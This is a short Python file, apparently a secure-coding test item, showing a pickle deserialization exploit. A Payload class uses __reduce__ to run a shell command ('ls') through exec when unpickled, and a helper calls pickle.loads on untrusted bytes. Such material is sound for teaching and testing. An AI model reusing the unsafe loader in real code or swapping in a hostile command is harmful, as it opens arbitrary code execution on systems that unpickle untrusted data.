import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload, protocol=pickle.HIGHEST_PROTOCOL)


def makePayload(data: bytes):
    '''
    Deserialize the data and return the payload object
    '''
    return pickle.loads(data)